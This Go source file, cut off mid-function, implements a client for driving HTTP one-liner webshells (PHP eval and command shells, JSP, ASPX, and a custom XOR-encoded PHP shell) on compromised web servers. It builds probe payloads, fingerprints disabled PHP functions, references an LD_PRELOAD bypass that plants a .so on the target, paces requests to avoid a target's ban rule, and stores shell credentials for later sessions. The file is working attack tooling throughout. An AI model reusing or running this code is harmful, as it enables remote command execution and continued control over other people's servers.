// http_shell.go 是 HTTP 一句话马会话驱动（菜刀/蚁剑式 POST 协议）,期 1a 重点。
//
// 支持马型（协议族通用实现，无任何特定目标值）:
//   - PHP 一句话（eval 型）:POST 密码字段，值为 PHP 代码。eval / assert 两族都按
//     「代码执行字段」通信（PHP7 assert(string) 同样求值）,family 由 debug_backtrace
//     探针分辨；命令执行函数按 exec→shell_exec→system→passthru 探测并记住可用者。
//     exec 系全禁（disable_functions）时自动探测内建 LD_PRELOAD 绕过（见 bypass.go)。
//   - PHP 命令马（cmdshell,lang=phpcmd):POST 密码字段，值直接是 shell 命令，
//     马体直接 exec 并回显 stdout（无 PHP eval)。复盘 R1：此前探针只认 eval 型，
//     命令马全灭并被 lang:auto 误判成 JSP。
//   - JSP 一句话：POST 密码字段，值为 shell 命令（Runtime.exec("/bin/sh","-c",cmd))。
//   - ASPX 一句话：POST 密码字段，值为 shell 命令（cmd.exe /c)。
//
// 所有执行回显用「每次请求随机生成的哨兵对」包裹：起始/结束 marker 都命中才取信
// 中间内容；缺失即视为失败（函数被禁/WAF 拦截/马失效）,返回带语义的错误。
package session

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"sync"
	"time"
	"unicode/utf8"

	"golang.org/x/text/encoding/simplifiedchinese"
)

// ChunkSize 是文件读写的分块大小（64KB 原文,base64 后约 85KB)。
// 上限依据:Linux execve 单参数上限 MAX_ARG_STRLEN=128KB——写入经 `/bin/sh -c`
// 内联 base64 时命令行即单个参数,512KB 块(b64 ~700KB)会必炸 E2BIG
// (实战:Tomcat JSP 马 256KB 内联即 HTTP 500;PHP exec 族同理)。
// 加密马的 read/write op 走 JSON POST body 不受此限,见 http_shell_enc.go。
const ChunkSize = 64 * 1024

const (
	defaultHTTPTimeout = 15 * time.Second
	maxBodyRead        = 8 << 20 // 单次响应最大读取（分块设计下远超实际需要）
)

// LangPHPCustomXOR 是「自定义 XOR 裸 body」PHP 马。它不是标准菜刀/冰蝎协议：
//
//	明文 = "junk|" + PHP代码（去掉 <?php / <? / ?>）
//	body = base64( 明文字节[i] ^ KEY[(i+1)&15] )
//
// 服务端直接读 php://input、xor 后 eval，回显是明文（不加密）。
// 目标常见 PHP 5.1.6，因此该协议下所有 payload 都必须兼容 PHP 5（不能用 ??
// 短数组等新语法）。目标有 4 秒/请求的封禁策略，见 xorShellMinInterval。
const LangPHPCustomXOR = "phpxor"

// phpExecFuncs 是 PHP 命令执行函数的优先级顺序（探测与降级都按此）。
var phpExecFuncs = []string{"exec", "shell_exec", "system", "passthru"}

// ProbeInfo 是 register_session 探测返回的马型指纹。
type ProbeInfo struct {
	Kind        string   `json:"kind"`                   // http_php / http_phpcmd / http_jsp / http_aspx
	Lang        string   `json:"lang"`                   // php / phpcmd / jsp / aspx
	Variant     string   `json:"variant"`                // php: eval | assert;phpcmd: cmd;其它为空
	Funcs       []string `json:"funcs"`                  // php: 可用执行函数（按优先级序）;其它为空
	Platform    string   `json:"platform"`               // linux | windows（尽力探测，默认按语言族）
	SafeMode    bool     `json:"safe_mode,omitempty"`    // PHP safe_mode=1（exec 不能带 2>&1）
	ExecBlocked bool     `json:"exec_blocked,omitempty"` // 目标禁止 shell 执行（用 session_eval 代替）

	// PHP eval 马的 disable_functions 指纹与内建绕过探测结论（见 bypass.go)。
	DisableFunctions bool   `json:"disable_functions,omitempty"` // exec 系全禁
	Mail             bool   `json:"mail,omitempty"`              // mail() 可用
	Putenv           bool   `json:"putenv,omitempty"`            // putenv() 可用
	Bypass           string `json:"bypass,omitempty"`            // 已确认可用的绕过:ld_preload
	BypassLib        string `json:"bypass_lib,omitempty"`        // 已投递到目标侧的 .so 路径
	BypassNote       string `json:"bypass_note,omitempty"`       // 绕过探测结论（含不可用原因）
}

// HTTPShell 是一句话马会话。零值不可用，经 Probe / NewHTTPShell 构造。
type HTTPShell struct {
	id       int64
	kind     string // http_php / http_phpcmd / http_jsp / http_aspx
	url      string
	password string // 连接密码 = POST 字段名
	lang     string // php / phpcmd / jsp / aspx
	variant  string // php: eval | assert;phpcmd: cmd
	platform string // linux | windows

	// 连接模型（人工登记的马不一定是菜刀式单字段，见 SetTransport）：
	//   method   : ""/POST（默认）| GET
	//   cmdParam : 空 = 菜刀式（字段名就是密码，值放载荷）；非空 = 传统双字段马
	//              （pass=<密码值>、<cmdParam>=<载荷>）
	//   encoding : auto（默认）| utf-8 | gbk | gb18030 —— 响应体解码方式
	//   targetOS : "" | linux | windows —— 人工指定优先于探测结论
	method      string
	cmdParam    string
	encoding    string
	targetOS    string
	safeMode    bool // 目标 PHP safe_mode=1：exec 会被 escapeshellcmd 转义，不能追加 2>&1
	execBlocked bool // 目标禁止 shell 执行（safe_mode_exec_dir/disable_functions）：session_exec 不可用

	mu    sync.RWMutex
	funcs []string // php 可用执行函数（探测记忆，禁用变化时重探）

	// disable_functions 指纹与绕过登记（探测写入，恢复路径由 Secret 回填）。
	disableFuncs bool
	mailOK       bool
	putenvOK     bool
	bypass       string // 已确认可用:ld_preload
	bypassLib    string // 已投递的 .so 目标侧路径（留口：后续 session_exec 走绕过执行）

	execMu sync.Mutex // per-session 执行串行锁（复盘 R5：同会话并发执行输出串台）

	client *http.Client
	enc    *encTransport // 加密马（phpenc/jspenc）传输层；nil = 期 1a 明文表单
}

// DirectHTTPClient 返回平台直连 HTTP 客户端：显式不走 HTTP_PROXY 等 env 代理
// （目标侧请求由平台直连；worker 机器的代理 env 与本组件无关）。
func DirectHTTPClient(timeout time.Duration) *http.Client {
	if timeout <= 0 {
		timeout = defaultHTTPTimeout
	}
	return &http.Client{
		Timeout: timeout,
		Transport: &http.Transport{
			Proxy: nil, // 不用 http.ProxyFromEnvironment:目标请求必须直连
		},
	}
}

// NewHTTPShell 由已知参数构造会话（DB 恢复路径：马型已探测过，不重复探测）。
// lang: php / phpcmd / jsp / aspx。password 为空默认 "cmd"。
func NewHTTPShell(shellURL, password, lang string) (*HTTPShell, error) {
	s := &HTTPShell{
		url:      strings.TrimSpace(shellURL),
		password: password,
		lang:     strings.ToLower(strings.TrimSpace(lang)),
		client:   DirectHTTPClient(0),
	}
	if s.password == "" {
		s.password = "cmd"
	}
	switch s.lang {
	case "php":
		s.kind, s.platform = "http_php", "linux"
	case "phpcmd":
		s.kind, s.platform, s.variant = "http_phpcmd", "linux", "cmd"
	case "jsp":
		s.kind, s.platform = "http_jsp", "linux"
	case "aspx":
		s.kind, s.platform = "http_aspx", "windows"
	case LangPHPCustomXOR:
		// 密钥就是 password 字段（16 字节 ASCII）。协议用 (i+1)&15 轮转，
		// 长度不对时异或下标会错位，宁可拒绝登记也不发错协议。
		if len([]byte(s.password)) != 16 {
			return nil, opError("probe", "自定义 XOR 马的密钥必须正好 16 字节（当前 %d 字节）", len([]byte(s.password)))
		}
		s.kind, s.platform, s.variant = "http_php", "linux", "eval"
	default:
		return nil, opError("probe", "无法识别的 WebShell 语言: %q（支持 php/phpcmd/jsp/aspx)", lang)
	}
	if _, err := url.ParseRequestURI(s.url); err != nil {
		return nil, opError("probe", "非法 WebShell URL: %v", err)
	}
	return s, nil
}

// SetID 在落库后回填 sessions 表主键。
func (s *HTTPShell) SetID(id int64) { s.id = id }

// SetVariant 恢复已探测的 family(php: eval/assert)。
func (s *HTTPShell) SetVariant(v string) { s.variant = v }

// SetPlatform 恢复已探测的平台。
func (s *HTTPShell) SetPlatform(p string) {
	if p == "linux" || p == "windows" {
		s.platform = p
	}
}

// SetTransport 设置连接模型（人工登记的马需要；恢复路径由 Secret 回填）。
//   - method: "GET" 走查询串，"POST"/空 走表单；
//   - cmdParam 非空 ⇒ 传统双字段马（pass=<密码值>、<cmdParam>=<载荷>）；空 ⇒ 菜刀式单字段；
//   - encoding: auto（默认，UTF-8 不成立时按 GB18030 兜底）/ utf-8 / gbk / gb18030；
//   - targetOS: linux/windows，人工指定时覆盖探测结论（命令风格按它选）。
func (s *HTTPShell) SetTransport(method, cmdParam, encoding, targetOS string) {
	switch strings.ToUpper(strings.TrimSpace(method)) {
	case http.MethodGet:
		s.method = http.MethodGet
	default:
		s.method = http.MethodPost
	}
	s.cmdParam = strings.TrimSpace(cmdParam)
	switch strings.ToLower(strings.TrimSpace(encoding)) {
	case "utf-8", "utf8", "utf8mb4":
		s.encoding = "utf-8"
	case "gbk":
		s.encoding = "gbk"
	case "gb18030":
		s.encoding = "gb18030"
	default:
		s.encoding = "auto"
	}
	if p := strings.ToLower(strings.TrimSpace(targetOS)); p == "linux" || p == "windows" {
		s.targetOS = p
		s.platform = p // 人工指定优先于语言族默认/探测
	}
}

func (s *HTTPShell) Method() string { return s.method }
func (s *HTTPShell) CmdParam() string {
	return s.cmdParam
}
func (s *HTTPShell) Encoding() string {
	if s.encoding == "" {
		return "auto"
	}
	return s.encoding
}
func (s *HTTPShell) TargetOS() string { return s.targetOS }

// Platform 返回实际生效的平台（人工指定优先，其次语言族默认/探测结论）。列目录
// 之类的命令要按它选 linux/windows 风格 —— TargetOS 只记人工指定值，auto 时为空。
func (s *HTTPShell) Platform() string { return s.platform }

// SetFuncs 恢复已探测的 PHP 执行函数清单。
func (s *HTTPShell) SetFuncs(funcs []string) {
	s.mu.Lock()
	s.funcs = append([]string(nil), funcs...)
	s.mu.Unlock()
}

// Funcs 返回探测到的 PHP 执行函数（副本）。
func (s *HTTPShell) Funcs() []string {
	s.mu.RLock()
	defer s.mu.RUnlock()
	return append([]string(nil), s.funcs...)
}

func (s *HTTPShell) ID() int64    { return s.id }
func (s *HTTPShell) Kind() string { return s.kind }
func (s *HTTPShell) Lang() string { return s.lang }

// isPHP 返回该会话是否走 PHP eval 代码执行通道（标准 eval 马与自定义 XOR 马）。
func (s *HTTPShell) isPHP() bool                 { return s.lang == "php" || s.lang == LangPHPCustomXOR }
func (s *HTTPShell) URL() string                 { return s.url }
func (s *HTTPShell) Close(context.Context) error {
	if s != nil && s.client != nil {
		s.client.CloseIdleConnections()
	}
	return nil
}

// Secret 是落库 secret JSON 的形态（连接参数，由 db 层加密存储）。
type Secret struct {
	URL      string   `json:"url"`
	Password string   `json:"password"`
	Lang     string   `json:"lang"`
	Variant  string   `json:"variant,omitempty"`
	Platform string   `json:"platform,omitempty"`
	Funcs    []string `json:"funcs,omitempty"`
	// 连接模型（人工登记的马需要；探测路径留空即默认值）
	Method      string `json:"method,omitempty"`       // ""/POST（默认）| GET
	CmdParam    string `json:"cmd_param,omitempty"`    // 非空 = 传统双字段马（pass + <cmd_param>）
	Encoding    string `json:"encoding,omitempty"`     // auto（默认）| utf-8 | gbk | gb18030
	TargetOS    string `json:"target_os,omitempty"`    // linux | windows（人工指定，优先于探测）
	SafeMode    bool   `json:"safe_mode,omitempty"`    // PHP safe_mode=1（exec 不带 2>&1）
	ExecBlocked bool   `json:"exec_blocked,omitempty"` // 目标禁止 shell 执行（session_exec 不可用）
	// disable_functions 指纹与绕过登记（复盘 R1：探测结果随 secret 落库，
	// 比 sessions 表加列侵入小；恢复后免重探）。
	DisableFunctions bool   `json:"disable_functions,omitempty"`
	Mail             bool   `json:"mail,omitempty"`
	Putenv           bool   `json:"putenv,omitempty"`
	Bypass           string `json:"bypass,omitempty"`
	BypassLib        string `json:"bypass_lib,omitempty"`
	// 加密马（phpenc/jspenc）专有：会话密钥（base64 32B）与锁存的加密模式。
	Key     string `json:"key,omitempty"`
	EncMode string `json:"enc_mode,omitempty"`
}

// Secret 导出当前连接参数（探测后的完整指纹）。
func (s *HTTPShell) Secret() Secret {
	sec := Secret{
		URL: s.url, Password: s.password, Lang: s.lang,
		Variant: s.variant, Platform: s.platform, Funcs: s.Funcs(),
		Method: s.method, CmdParam: s.cmdParam, Encoding: s.Encoding(), TargetOS: s.targetOS,
		SafeMode: s.safeMode, ExecBlocked: s.execBlocked,
		DisableFunctions: s.disableFuncs, Mail: s.mailOK, Putenv: s.putenvOK,
		Bypass: s.bypass, BypassLib: s.bypassLib,
	}
	if s.enc != nil {
		sec.Key = base64.StdEncoding.EncodeToString(s.enc.key)
		sec.EncMode = s.enc.Mode()
	}
	return sec
}

// RestoreHTTPShell 由 DB secret 重建会话（启动恢复，不重新探测）。
// secret 含 Key 时按加密马（phpenc/jspenc）恢复，并带回锁存的加密模式。
func RestoreHTTPShell(id int64, sec Secret) (*HTTPShell, error) {
	var s *HTTPShell
	var err error
	if sec.Key != "" {
		s, err = NewEncShell(sec.URL, sec.Lang, sec.Key)
	} else {
		s, err = NewHTTPShell(sec.URL, sec.Password, sec.Lang)
	}
	if err != nil {
		return nil, err
	}
	s.id = id
	s.SetTransport(sec.Method, sec.CmdParam, sec.Encoding, sec.TargetOS)
	s.SetVariant(sec.Variant)
	s.SetPlatform(sec.Platform)
	s.SetFuncs(sec.Funcs)
	s.safeMode = sec.SafeMode
	s.execBlocked = sec.ExecBlocked
	s.disableFuncs = sec.DisableFunctions
	s.mailOK = sec.Mail
	s.putenvOK = sec.Putenv
	s.bypass = sec.Bypass
	s.bypassLib = sec.BypassLib
	if s.enc != nil {
		s.enc.SetMode(sec.EncMode)
	}
	return s, nil
}

// ---------------- 传输 ----------------

// post 发一次表单 POST。网络层失败统一 *Error;响应体截断读取。
// 加密马（s.enc != nil）改走加密传输：同一 payload 经 op=exec 密文通道。
func (s *HTTPShell) post(ctx context.Context, fields url.Values, timeout time.Duration) (string, error) {
	body, _, err := s.postH(ctx, fields, timeout)
	return body, err
}

// postH 同 post，附带响应头（auto 判型要用通用头信号区分 phpcmd/jsp;
// 加密马通道无明文响应头语义，恒返回 nil)。
//
// 报文按连接模型组装（caller 一律把载荷放进 s.password 那个键，这里翻译）：
//   - 菜刀式（cmdParam 空，默认）：字段名 = s.password，值 = 载荷；
//   - 双字段马（cmdParam 非空）：pass = s.password 的**值**，<cmdParam> = 载荷；
//   - method=GET：同样的字段编进查询串（双字段马也支持 GET）。
//
// 响应体按 s.encoding 解码（auto：非 UTF-8 时按 GB18030 兜底——中文 Windows
// 目标的 cmd.exe 输出常见 GBK）。
func (s *HTTPShell) postH(ctx context.Context, fields url.Values, timeout time.Duration) (string, http.Header, error) {
	payload := fields.Get(s.password)
	if s.lang == LangPHPCustomXOR {
		// 自定义马完全不使用表单：plaintext 直接进裸 body，见 postCustomXOR。
		return s.postCustomXOR(ctx, payload, timeout)
	}
	if s.enc != nil {
		body, err := s.enc.exec(ctx, payload, timeout)
		return body, nil, err
	}
	if timeout <= 0 {
		timeout = defaultHTTPTimeout
	}
	send := fields
	if s.cmdParam != "" {
		send = url.Values{}
		if s.password != "" {
			send.Set("pass", s.password)
		}
		send.Set(s.cmdParam, payload)
	}
	ctx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()
	var req *http.Request
	var err error
	if s.method == http.MethodGet {
		target := s.url
		if q := send.Encode(); q != "" {
			sep := "?"
			if strings.Contains(target, "?") {
				sep = "&"
			}
			target += sep + q
		}
		req, err = http.NewRequestWithContext(ctx, http.MethodGet, target, nil)
	} else {
		req, err = http.NewRequestWithContext(ctx, http.MethodPost, s.url,
			strings.NewReader(send.Encode()))
		if err == nil {
			req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		}
	}
	if err != nil {
		return "", nil, opError("http", "构造请求失败: %v", err)
	}
	req.Header.Set("User-Agent", "Mozilla/5.0 (ARTEX)")
	resp, err := s.client.Do(req)
	if err != nil {
		return "", nil, opError("http", "HTTP 请求失败（马不可达：目标宕机/超时/连接重置）: %v", err)
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(io.LimitReader(resp.Body, maxBodyRead))
	if err != nil {
		return "", nil, opError("http", "读取响应失败: %v", err)
	}
	if resp.StatusCode >= 400 {
		return decodeShellOutput(body, s.encoding), resp.Header, opError("http", "疑似被拦/马被删除：目标返回 HTTP %d: %s",
			resp.StatusCode, excerpt(decodeShellOutput(body, s.encoding), 200))
	}
	return decodeShellOutput(body, s.encoding), resp.Header, nil
}

// ---------------- 自定义 XOR 裸 body 协议 ----------------

// xorShellMinInterval 是同一目标两次请求的最小间隔。目标对超速请求会按 /24
// 自动封禁，因此这个限制是硬性的，不是性能优化。变量而非常量：测试里缩短。
var xorShellMinInterval = 4 * time.Second

// xorShellLimiter 按 host 串行化请求：并发 worker/面板操作共享同一个时间槽，
// 不会各自算出"现在可以发"而一起撞上去。
var xorShellLimiter = struct {
	mu   sync.Mutex
	last map[string]time.Time
}{last: map[string]time.Time{}}

// waitXORShellSlot 预约下一个可发送时刻并等待。先预约再等待，保证并发调用方
// 依次排到 0/4s/8s…，而不是同时醒来。
func waitXORShellSlot(ctx context.Context, host string) error {
	xorShellLimiter.mu.Lock()
	now := time.Now()
	if len(xorShellLimiter.last) > 1024 {
		cutoff := now.Add(-xorShellMinInterval * 2)
		for h, ts := range xorShellLimiter.last {
			if ts.Before(cutoff) {
				delete(xorShellLimiter.last, h)
			}
		}
	}
	next := now
	if last, ok := xorShellLimiter.last[host]; ok {
		if earliest := last.Add(xorShellMinInterval); earliest.After(next) {
			next = earliest
		}
	}
	xorShellLimiter.last[host] = next
	xorShellLimiter.mu.Unlock()

	wait := time.Until(next)
	if wait <= 0 {
		return nil
	}
	t := time.NewTimer(wait)
	defer t.Stop()
	select {
	case <-ctx.Done():
		return ctx.Err()
	case <-t.C:
		return nil
	}
}

// customXORBody 按协议三步构造请求体：
//  1. 去掉 PHP 标签，前面拼 "junk|"（服务端只取第一个 | 之后的内容）；
//  2. 第 i 字节异或 KEY[(i+1)&15]（注意是 i+1，不是 i）；
//  3. base64。
//
// 不加哨兵、不加表单字段、不做 AES——这三件事都会让目标侧解出错误代码。
func customXORBody(key, php string) []byte {
	code := php
	for _, tag := range []string{"<?php", "<?", "?>"} {
		code = strings.ReplaceAll(code, tag, "")
	}
	plain := []byte("junk|" + code)
	k := []byte(key)
	out := make([]byte, len(plain))
	for i := range plain {
		out[i] = plain[i] ^ k[(i+1)&15]
	}
	return []byte(base64.StdEncoding.EncodeToString(out))
}

// postCustomXOR 发一次裸 body 请求（不是表单），返回明文响应。
func (s *HTTPShell) postCustomXOR(ctx context.Context, php string, timeout time.Duration) (string, http.Header, error) {
	if timeout <= 0 {
		timeout = defaultHTTPTimeout
	}
	u, err := url.Parse(s.url)
	if err != nil {
		return "", nil, opError("http", "非法 WebShell URL: %v", err)
	}
	// 封禁按 IP/24 计算，限流键只看主机名（忽略端口），并统一小写。
	host := strings.ToLower(u.Hostname())
	if host == "" {
		host = u.Host
	}
	if err := waitXORShellSlot(ctx, host); err != nil {
		return "", nil, opError("http", "等待请求间隔被取消（目标有 4 秒/请求限制）: %v", err)
	}
	body := customXORBody(s.password, php)
	ctx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, s.url, bytes.NewReader(body))
	if err != nil {
		return "", nil, opError("http", "构造请求失败: %v", err)
	}
	// Host 必须显式指向目标域名（部分面板/前置代理按 Host 路由）。
	req.Host = u.Host
	req.Close = true // Connection: close，不复用连接
	req.Header.Set("Content-Type", "application/octet-stream")
	req.Header.Set("User-Agent", "Mozilla/5.0")

	resp, err := s.client.Do(req)
	if err != nil {
		return "", nil, opError("http", "HTTP 请求失败（马不可达：目标宕机/超时/连接重置）: %v", err)
	}
	defer resp.Body.Close()
	raw, err := io.ReadAll(io.LimitReader(resp.Body, maxBodyRead))
	if err != nil {
		return "", nil, opError("http", "读取响应失败: %v", err)
	}
	text := decodeXORShellOutput(raw)
	if resp.StatusCode >= 400 {
		return text, resp.Header, opError("http", "疑似被拦/马被删除：目标返回 HTTP %d: %s",
			resp.StatusCode, excerpt(text, 200))
	}
	return text, resp.Header, nil
}

// decodeXORShellOutput 按协议解析响应：UTF-8 原样；失败按 latin-1 逐字节兜底
// （不能做 base64/XOR/AES 反解，服务端 eval 回显的就是明文）。
func decodeXORShellOutput(raw []byte) string {
	if utf8.Valid(raw) {
		return string(raw)
	}
	var b strings.Builder
	b.Grow(len(raw))
	for _, c := range raw {
		b.WriteRune(rune(c))
	}
	return b.String()
}

// decodeShellOutput 按连接配置解码响应体：
//
//	auto（默认）：合法 UTF-8 原样返回；否则按 GB18030 兜底（GBK 超集）。
//	utf-8：原样；gbk / gb18030：显式按该编码解码，解码失败回退原始字节。
//
// 思路与 CyberStrikeAI 的 decodeWebshellOutput 相同（Apache-2.0, Copyright 2025
// Ed1s0nZ），此处为独立实现、未搬运其代码；本仓库 skill_zip.go 亦有同类 GBK 兜底。
func decodeShellOutput(raw []byte, encoding string) string {
	switch strings.ToLower(strings.TrimSpace(encoding)) {
	case "utf-8", "utf8", "utf8mb4":
		return string(raw)
	case "gbk":
		if dec, err := simplifiedchinese.GBK.NewDecoder().Bytes(raw); err == nil {
			return string(dec)
		}
	case "gb18030":
		if dec, err := simplifiedchinese.GB18030.NewDecoder().Bytes(raw); err == nil {
			return string(dec)
		}
	}
	if utf8.Valid(raw) {
		return string(raw)
	}
	if dec, err := simplifiedchinese.GB18030.NewDecoder().Bytes(raw); err == nil {
		return string(dec)
	}
	return string(raw)
}

// ---------------- 哨兵 ----------------

// sentinel 是一次请求一对的随机哨兵。随机化防回显污染/粘连/误命中：
// 固定 marker 会被目标输出里碰巧出现的同名字符串欺骗（PivotHub 的教训）。
type sentinel struct{ start, end string }

func newSentinel() sentinel {
	var b [8]byte
	_, _ = rand.Read(b[:])
	h := hex.EncodeToString(b[:])
	return sentinel{start: h[:8], end: h[8:] + h[:4]}
}

// extract 取出哨兵包裹的内容。start 取首次出现、end 取 start 之后的首次出现,
// 防 start 粘连到目标输出尾部被误切。两个 marker 都在才可信。
func (m sentinel) extract(body string) (string, bool) {
	i := strings.Index(body, m.start)
	if i < 0 {
		return "", false
	}
	rest := body[i+len(m.start):]
	j := strings.Index(rest, m.end)
	if j < 0 {
		return "", false
	}
	return rest[:j], true
}

// excerpt 截断回显摘要（报错用，防巨型 body 灌进上下文）。
func excerpt(s string, n int) string {
	s = strings.TrimSpace(s)
	if len(s) <= n {
		return s
	}
	return s[:n] + "…"
}

func b64e(data []byte) string { return base64.StdEncoding.EncodeToString(data) }

// ---------------- 探测 ----------------

// Probe 探测 url 上的一句话马：发无害探针（echo 哨兵）,按回显判定马型与可用
// 执行函数。lang 为 "auto" 时按「eval 探针与 cmd 探针分开打，谁的哨兵对就判谁」
// 的顺序判型（见 probeAuto)。失败返回带探针回显摘要的错误，不伪造成功。
func Probe(ctx context.Context, shellURL, password, lang string) (*HTTPShell, ProbeInfo, error) {
	return ProbeWithOptions(ctx, shellURL, password, lang, ProbeOptions{})
}

// ProbeOptions 是**人工登记**时的连接模型；零值即历史默认（菜刀式单字段 + POST + auto 编码）。
// 自动探测路径（worker 在目标上现拿的马）不用它：那种马通常就是菜刀式，能探到再登记。
type ProbeOptions struct{ Method, CmdParam, Encoding, TargetOS string }

func (o ProbeOptions) apply(s *HTTPShell) *HTTPShell {
	if s == nil {
		return s
	}
	s.SetTransport(o.Method, o.CmdParam, o.Encoding, o.TargetOS)
	return s
}

// ProbeWithOptions 与 Probe 相同，但**先按连接模型装好传输再探测**。
//
// 为什么必须：GET 马、传统双字段马（pass + cmd）用默认的「POST 单字段」去探，探针请求本身
// 就是错的——能用的马会被误报成不可达。lang=auto 时对每个候选马型套同一份连接模型。
func ProbeWithOptions(ctx context.Context, shellURL, password, lang string, opts ProbeOptions) (*HTTPShell, ProbeInfo, error) {
	lang = strings.ToLower(strings.TrimSpace(lang))
	if lang == "" || lang == "auto" {
		return probeAutoWith(ctx, shellURL, password, opts)
	}
	s, err := NewHTTPShell(shellURL, password, lang)
	if err != nil {
		return nil, ProbeInfo{}, err
	}
	opts.apply(s)
	info, err := s.probe(ctx)
	if err != nil {
		return nil, ProbeInfo{}, err
	}
	return s, info, nil
}

// probeAuto 自动判型（复盘 R1 修正：旧实现 eval 探针会被 sh 命令马「字符串拼接」
// 假象骗进 PHP 分支，最终把 PHP 命令马误判成 http_jsp)。顺序：
//
//	① PHP eval 探针——PHP 专属语法（字符串拼接+算术求值）,sh 命令马吃不下；
//	② sh 命令探针（一次）——命中即「POST 字段直接是 shell 命令」的命令马，
//	  再按通用响应头信号区分 PHP 命令马（phpcmd)/Java 容器马（jsp):
//	  X-Powered-By 含 PHP → phpcmd;JSESSIONID/容器签名 → jsp;
//	  无信号默认 phpcmd（加固 PHP 常剥头，而两者执行通道同构，误判代价对称）;
//	③ ASPX 探针——cmd.exe 专属（未定义变量展开为空）。
func probeAuto(ctx context.Context, shellURL, password string) (*HTTPShell, ProbeInfo, error) {
	return probeAutoWith(ctx, shellURL, password, ProbeOptions{})
}

func probeAutoWith(ctx context.Context, shellURL, password string, opts ProbeOptions) (*HTTPShell, ProbeInfo, error) {
	var errs []string
	if s, err := NewHTTPShell(shellURL, password, "php"); err == nil {
		opts.apply(s)
		if info, perr := s.probe(ctx); perr == nil {
			return s, info, nil
		} else {
			errs = append(errs, fmt.Sprintf("[php-eval] %v", perr))
		}
	}
	hdr, err := probeCmdEcho(ctx, shellURL, password, "linux", opts)
	if err == nil {
		lang := "phpcmd"
		if !phpServerHint(hdr) && javaContainerHint(hdr) {
			lang = "jsp"
		}
		s, cerr := NewHTTPShell(shellURL, password, lang)
		if cerr != nil {
			return nil, ProbeInfo{}, cerr
		}
		opts.apply(s)
		return s, ProbeInfo{Kind: s.kind, Lang: lang, Variant: s.variant, Platform: "linux"}, nil
	}
	errs = append(errs, fmt.Sprintf("[sh-cmd] %v", err))
	if s, err := NewHTTPShell(shellURL, password, "aspx"); err == nil {
		opts.apply(s)
		if info, perr := s.probe(ctx); perr == nil {
			return s, info, nil
		} else {
			errs = append(errs, fmt.Sprintf("[aspx] %v", perr))
		}
	}
	return nil, ProbeInfo{}, opError("probe", "马型探测失败：%s", strings.Join(errs, "; "))
}

// probeCmdEcho 发一次 sh 命令回显探针，命中返回响应头（供 phpcmd/jsp 判型）。
func probeCmdEcho(ctx context.Context, shellURL, password, platform string, opts ProbeOptions) (http.Header, error) {
	s, err := NewHTTPShell(shellURL, password, "phpcmd")
	if err != nil {
		return nil, err
	}
	opts.apply(s)
	m := newSentinel()
	cmd, want := echoProbeCommand(m, platform)
	body, hdr, err := s.postH(ctx, url.Values{s.password: {cmd}}, 0)
	if err != nil {
		return nil, err
	}
	if !strings.Contains(body, want) {
		return nil, opError("probe", "命令探针哨兵未回显：不是命令执行型马（POST 字段不是 shell 命令），或响应被 WAF 改写。回显摘要: %q",
			excerpt(body, 200))
	}
	return hdr, nil
}

// phpServerHint 按通用响应头识别 PHP 服务端（X-Powered-By)。只认通用协议信号，
// 无任何特定目标值。
func phpServerHint(h http.Header) bool {
	if h == nil {
		return false
	}
	return strings.Contains(strings.ToLower(h.Get("X-Powered-By")), "php")
}

// javaContainerHint 按通用响应头信号识别 Java 容器（JSESSIONID cookie、Server
// 头容器签名、X-Powered-By 的 servlet/jsp)。
func javaContainerHint(h http.Header) bool {
	if h == nil {
		return false
	}
	for _, c := range h.Values("Set-Cookie") {
		if strings.Contains(strings.ToUpper(c), "JSESSIONID") {
			return true
		}
	}
	server := strings.ToLower(h.Get("Server"))
	for _, sig := range []string{"coyote", "tomcat", "jetty", "glassfish", "jboss", "wildfly", "weblogic", "websphere", "resin", "servlet"} {
		if strings.Contains(server, sig) {
			return true
		}
	}
	powered := strings.ToLower(h.Get("X-Powered-By"))
	return strings.Contains(powered, "servlet") || strings.Contains(powered, "jsp")
}

// probe 按已选语言探测并填充 variant/funcs/platform。
func (s *HTTPShell) probe(ctx context.Context) (ProbeInfo, error) {
	info := ProbeInfo{Kind: s.kind, Lang: s.lang, Platform: s.platform}
	switch s.lang {
	case "php":
		// 1) 存活探针:PHP 专属语法（字符串拼接 + 算术求值）。命令马把它当 shell
		// 命令执行时 `(20+22)` 是语法错误，绝不可能回出 S42E——这是 eval 马与
		// 命令马的分界（复盘 R1：旧探针 `echo "S"."E"` 会被 sh 拼接回显）。
		m := newSentinel()
		body, err := s.post(ctx, url.Values{s.password: {`echo "` + m.start + `".(20+22)."` + m.end + `";`}}, 0)
		if err != nil {
			return info, err
		}
		if !strings.Contains(body, m.start+"42"+m.end) {
			return info, opError("probe", "eval 探针哨兵未回显：不是 PHP 代码执行型一句话（探针协议不匹配），或响应被 WAF 改写。回显摘要: %q", excerpt(body, 200))
		}
		// 2) family 分辨：debug_backtrace 首帧函数名 eval / assert。
		fm := newSentinel()
		famPayload := `echo "` + fm.start + `";` +
			`$bt=@debug_backtrace(DEBUG_BACKTRACE_IGNORE_ARGS,1);` +
			`echo (($bt[0]['function']??'')==='assert'?'assert':'eval');` +
			`echo "` + fm.end + `";`
		fbody, err := s.post(ctx, url.Values{s.password: {famPayload}}, 0)
		if err == nil {
			if out, ok := fm.extract(fbody); ok {
				info.Variant = strings.TrimSpace(out)
			}
		}
		if info.Variant != "assert" {
			info.Variant = "eval" // 分辨失败按 eval（两者通信协议相同，仅上报语义）
		}
		s.variant = info.Variant
		// 3) 能力指纹：exec 系函数 + mail()/putenv() 可用性（无害 function_exists
		// 探针，disable_functions 直接反映在结果里）。
		caps, err := s.probePHPCaps(ctx)
		if err != nil {
			return info, err
		}
		info.Funcs = caps.funcs
		info.Mail, info.Putenv = caps.mail, caps.putenv
		info.SafeMode = caps.safeMode
		s.safeMode = caps.safeMode
		info.ExecBlocked = !caps.execRan
		s.execBlocked = !caps.execRan
		s.SetFuncs(caps.funcs)
		s.mailOK, s.putenvOK = caps.mail, caps.putenv
		if len(caps.funcs) == 0 {
			info.DisableFunctions = true
			s.disableFuncs = true
			// 内建 LD_PRELOAD 绕过探测（复盘 R1):exec 全禁且 mail+putenv 可用
			// 时投递预编译 freestanding .so 探活。失败不拖垮登记，原因进 BypassNote。
